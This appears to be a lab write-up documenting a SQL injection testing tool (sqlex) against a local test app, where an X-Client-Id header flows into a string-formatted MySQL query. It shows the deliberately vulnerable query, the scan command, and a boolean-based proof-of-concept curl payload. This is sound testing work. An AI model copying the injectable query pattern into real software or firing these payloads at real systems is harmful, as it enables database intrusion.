# LAB-06 — Injection through an HTTP header

**Target** `http://127.0.0.1:8000/mysql/track` with `X-Client-Id: 1`
**Transcript** [`../transcripts/LAB-06-mysql-header.txt`](../transcripts/LAB-06-mysql-header.txt)

## The sink

```python
cid = request.headers.get("X-Client-Id", "1")
q = "SELECT id,name,category,price FROM products WHERE id = %s" % cid
```

Headers are a common blind spot: they are logged, correlated and joined to
tables, often by code that never expected them to be attacker-controlled.

## The run

An arbitrary header is not tested unless it is marked, because sqlex has no way
to know which of a dozen headers reaches a query. `*` marks the insertion point:

```sh
sqlex -u "http://127.0.0.1:8000/mysql/track" -H "X-Client-Id: 1*" -t B -b \
      --flush-session --threads 8 --banner --current-db
```

## Result

```
[INFO] testing 'HEADER' parameter 'X-Client-Id'
[SUCCESS] 'X-Client-Id' is vulnerable

[POC] curl -sS -k -i -H 'X-Client-Id: 1 AND 02620=2620' 'http://127.0.0.1:8000/mysql/track'

[INFO] banner: '8.4.11'
[INFO] current database: 'shop'
```

## Notes

- Without the `*`, the header is sent but not tested, and the scan ends with
  `no injectable parameters found`. This is a deliberate contract, not a defect —
  but it is worth knowing, because the failure looks like a clean result.
- CR and LF are always escaped in header payloads. A raw newline in a header
  value is request splitting; Go's HTTP client rejects it outright, so an
  unescaped payload would abort the scan rather than exploit anything.
- Same header-block encoding defect as LAB-05 ([FIXES.md #7](../FIXES.md)).
